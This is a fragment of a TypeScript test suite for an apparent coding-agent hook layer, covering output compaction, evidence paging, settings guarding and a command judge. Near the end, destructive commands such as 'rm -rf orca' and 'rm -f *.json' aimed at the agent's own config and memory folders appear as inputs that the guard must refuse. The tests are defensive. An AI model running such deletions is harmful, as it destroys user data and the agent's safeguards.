  assert.equal(missingCwd.result.exitCode, 1);
  assert.match(missingCwd.errText, /does not exist/i);

  // 4. Breaker #2: guardFolder validates BEFORE writing (broken runtime preserves prior settings.local.json) + botHooksUpToDate
  installScripts(plugin, home.app);
  const guardDir = join(root, "guard-check");
  mkdirSync(join(guardDir, ".claude"), { recursive: true });
  const originalSettings = JSON.stringify({ keep: "prior" }, null, 2) + "\n";
  writeFileSync(join(guardDir, ".claude/settings.local.json"), originalSettings);
  assert.equal(botHooksUpToDate(home, guardDir, process.execPath), false);
  assert.throws(() => guardFolder(home, guardDir, "/no/such/runtime", true));
  assert.equal(readFileSync(join(guardDir, ".claude/settings.local.json"), "utf8"), originalSettings, "failed probe must not overwrite prior settings");
  guardFolder(home, guardDir, process.execPath, true);
  assert.equal(botHooksUpToDate(home, guardDir, process.execPath), true);

  // 5. Breaker #4 & #6: shouldBypassBashCompaction bypasses `./desk run` without false-positive substring bypasses
  assert.equal(shouldBypassBashCompaction("./desk run --json -- npm test", '{"ok":true}', dir), true);
  assert.equal(shouldBypassBashCompaction("./desk run --max-chars 10000 -- cat 6kb.txt", "raw", dir), true);
  assert.equal(shouldBypassBashCompaction("cd ~/.orca/bots/clyde && ./desk output abc12345 --full | head -n 20", "raw", dir), true);
  assert.equal(shouldBypassBashCompaction(`cat ${dir}/abc12345.txt`, "raw", dir), true);
  assert.equal(shouldBypassBashCompaction("CLYDE_RAW_OUTPUT=1 cat big.txt", "raw", dir), true);
  for (const shouldCompact of [
    'git log --grep "tool-output/" -p',
    'rg "tool-output/"',
    "echo checking tool-output/ && npm test",
    'git log --grep "./desk output" -p',
    'echo "see ./desk output" && cat big',
    'rg "CLYDE_RAW_OUTPUT=1"',
  ]) {
    assert.equal(shouldBypassBashCompaction(shouldCompact, "regular output", dir), false, `must NOT bypass: ${shouldCompact}`);
  }
  // PostToolUseFailure skips `./desk run` failures and omits `./desk run` advice for MCP failures
  assert.equal(
    processConciseHook({ tool_name: "Bash", tool_input: { command: "./desk run -- npm test" }, error: "Exit code 1\n" + "e".repeat(6000) }, "PostToolUseFailure", home.dir),
    null,
  );
  const mcpFail = processConciseHook({ tool_name: "mcp__orca_clyde__recall", error: "FatalError: boom\n" + "m".repeat(6000) }, "PostToolUseFailure", home.dir) as any;
  assert.ok(mcpFail?.hookSpecificOutput?.additionalContext);
  assert.doesNotMatch(mcpFail.hookSpecificOutput.additionalContext, /exit 1/);
  assert.doesNotMatch(mcpFail.hookSpecificOutput.additionalContext, /\.\/desk run/);

  // 6. Breaker #5: splitMcpEnvelope preserves feedback footer even with trailing "\n" and "\r\n"
  const recallWithNl = [
    "retrieval 11111111-2222-3333-4444-555555555555",
    "",
    ...Array.from({ length: 40 }, (_, i) => `[${i + 1}] note-${i}: ` + "detail ".repeat(40)),
    "",
    'After using these, call feedback(retrieval_id="11111111-2222-3333-4444-555555555555", entries=[{entry_id, verdict: used|irrelevant|wrong}]), or nothing_useful=true.',
    "",
  ].join("\n");
  const compactNl = compactOutput({ text: recallWithNl, maxChars: 600, evidenceDir: dir, preserveMcpHeaders: true });
  assert.ok(compactNl.text.length <= 600);
  assert.match(compactNl.text, /retrieval 11111111-2222-3333-4444-555555555555/);
  assert.match(compactNl.text, /call feedback\(retrieval_id="11111111-2222-3333-4444-555555555555"/);

  // 7. Breaker #8: readEvidence --tail computes exact nextOffset on LF and CRLF files
  const lfRaw = "hdr\nFIRST_" + "x".repeat(3000) + "\n";
  const lfSaved = compactOutput({ text: lfRaw, maxChars: 500, evidenceDir: dir });
  const lfTail = readEvidence(dir, lfSaved.id!, { tail: 1, limit: 1000 });
  assert.equal(lfTail.hasMore, true);
  assert.equal(lfTail.nextOffset, 4);
  assert.ok(lfRaw.slice(lfTail.nextOffset!).startsWith("FIRST_"));

  const crlfRaw = "L1\r\nSTART2_" + "a".repeat(500) + "\r\nL3\r\nL4\r\nL5\r\n";
  const crlfSaved = compactOutput({ text: crlfRaw, maxChars: 400, evidenceDir: dir });
  const crlfTail = readEvidence(dir, crlfSaved.id!, { tail: 4, limit: 100 });
  assert.equal(crlfTail.hasMore, true);
  assert.equal(crlfTail.nextOffset, 4);
  assert.ok(crlfRaw.slice(crlfTail.nextOffset!).startsWith("START2_"));

  // 8. Breaker #9: runConcise preserves signal name & 128+signum exit code
  const killed = runConcise(home, ["--", process.execPath, "-e", "process.kill(process.pid, 'SIGKILL')"], root);
  assert.equal(killed.result.ok, false);
  assert.equal(killed.result.signal, "SIGKILL");
  assert.ok(killed.result.exitCode > 128);
  assert.match(killed.errText, /terminated by signal SIGKILL/);

  // 9. Breaker #10: empty stdout + stderr + persistedOutputPath routes into updated.stdout; tight maxChars keeps Inspect ID
  const persistedFile = join(root, "persisted-stdout.txt");
  writeFileSync(persistedFile, "PERSISTED_HEAD\n" + "p".repeat(6000) + "\nPERSISTED_TAIL\n");
  const routed = processConciseHook(
    {
      tool_name: "Bash",
      tool_input: { command: "echo big" },
      tool_response: { stdout: "", stderr: "minor warn\n", persistedOutputPath: persistedFile, interrupted: false, isImage: false, noOutputExpected: false },
    },
    "PostToolUse",
    home.dir,
  ) as any;
  assert.equal(routed.hookSpecificOutput.updatedToolOutput.stderr, "");
  assert.match(routed.hookSpecificOutput.updatedToolOutput.stdout, /PERSISTED_HEAD/);

  const longEvDir = join(root, "a".repeat(80), "b".repeat(80), "c".repeat(80), "tool-output");
  const tightLong = compactOutput({ text: "Q".repeat(5000), maxChars: 400, evidenceDir: longEvDir });
  assert.ok(tightLong.text.length <= 400);
  assert.match(tightLong.text, new RegExp(`Inspect: \\./desk output ${tightLong.id}`));

  // 10. Breaker Low: minified single-line JSON error surfaces in extractFindings + escaping .meta.json symlink ignored by listEvidence
  const minifiedErr = '{"ok":false,"data":"' + "a".repeat(4500) + '","error":"FatalError: boom"}';
  assert.ok(extractFindings(minifiedErr, true).some((f) => f.includes("FatalError: boom")));

  const outsideMeta = join(root, "outside.meta.json");
  writeFileSync(outsideMeta, JSON.stringify({ id: "escaped1", tool: "Bash", isError: false, createdAt: new Date().toISOString(), totalChars: 1, totalBytes: 1, totalLines: 1, stderrChars: 0, stderrBytes: 0, stderrLines: 0 }));
  symlinkSync(outsideMeta, join(dir, "escaped1.meta.json"));
  assert.equal(listEvidence(dir, 100).some((m) => m.id === "escaped1"), false);

  // 11. Live verification catches: persistedOutputPath stripped on compacted Bash, EPIPE clean on `| head -n 1`,
  // non-runtime `echo core/bot.ts run` does NOT bypass, `env ./desk run` DOES bypass, `--cwd ~/.codex`/`~/.clyde`/`~+/memory` blocked, stale matcher detected
  assert.equal(routed.hookSpecificOutput.updatedToolOutput.persistedOutputPath, undefined);
  assert.equal(routed.hookSpecificOutput.updatedToolOutput.persistedOutputSize, undefined);

  const headPipe = spawnSync("/bin/sh", ["-c", `"${process.execPath}" "${botScript}" output "${parsedRun.id}" --full | head -n 1`], { env, encoding: "utf8" });
  assert.equal(headPipe.status, 0);
  assert.equal(headPipe.stderr, "", "piped `| head -n 1` must not emit unhandled EPIPE stack trace");

  assert.equal(shouldBypassBashCompaction("echo core/bot.ts run", "plain", dir), false);
  assert.equal(shouldBypassBashCompaction("rg core/bot.ts run", "plain", dir), false);
  assert.equal(shouldBypassBashCompaction("git diff core/bot.ts output", "plain", dir), false);
  assert.equal(shouldBypassBashCompaction("env FOO=1 ./desk run --json -- ls", "plain", dir), true);
  assert.equal(shouldBypassBashCompaction("env ./desk output abc12345 --full", "plain", dir), true);

  for (const extraBad of [
    "./desk run --cwd ~/.codex -- rm -f *.json",
    "./desk run --cwd ~/.clyde -- rm -rf orca",
    "./desk run --cwd ~+/memory -- ls",
  ]) {
    assert.ok(judgeCommand(extraBad, botCtx), `expected refusal for: ${extraBad}`);
  }

  const prevRaw = process.env.CLYDE_RAW_OUTPUT;
  process.env.CLYDE_RAW_OUTPUT = "1";
  try {
    assert.equal(processConciseHook({ tool_name: "mcp__orca_clyde__recall", tool_response: [{ type: "text", text: "X".repeat(6000) }] }, "PostToolUse", home.dir), null);
  } finally {
    if (prevRaw === undefined) delete process.env.CLYDE_RAW_OUTPUT;
    else process.env.CLYDE_RAW_OUTPUT = prevRaw;
  }

  const staleSettings = JSON.parse(readFileSync(join(guardDir, ".claude/settings.local.json"), "utf8"));
  staleSettings.hooks.PostToolUse[0].matcher = "Bash";
  writeFileSync(join(guardDir, ".claude/settings.local.json"), JSON.stringify(staleSettings, null, 2));
  assert.equal(botHooksUpToDate(home, guardDir, process.execPath), false, "stale matcher must trigger hook refresh");

  // 12. Breaker Probe A/B: outputEvidence carries --grep/--stderr in `more:` hint, and sliceWindowSafe handles NaN safely
  const grepSource = Array.from({ length: 80 }, (_, i) => `MATCH_LINE_${i}: ${"g".repeat(60)}`).join("\n");
  const savedGrep = compactOutput({ text: "stdout\n", stderr: grepSource, exitCode: 1, isError: true, toolName: "Bash", evidenceDir: dir });
  const pagedGrep = outputEvidence(home, [savedGrep.id!, "--stderr", "--grep", "MATCH_LINE", "--limit", "500"]);
  assert.match(pagedGrep.text, /--stderr --grep 'MATCH_LINE'/);
  assert.deepEqual(sliceWindowSafe("abc", Number.NaN, 5), { slice: "abc", start: 0, end: 3 });
  assert.deepEqual(sliceWindowSafe("abc", 0, Number.NaN), { slice: "", start: 0, end: 0 });
  assert.equal(sliceTailSafe("🌐🌐", 1, true), "🌐");
  assert.equal(shouldBypassBashCompaction(`env cat ${dir}/abc12345.txt`, "plain", dir), true);
  assert.ok(judgeCommand(`./desk run -- env -C ${botDir}/.claude rm -f *.json`, botCtx));
  assert.ok(judgeCommand(`./desk run -- env -C ${botDir}/memory ls`, botCtx));
});
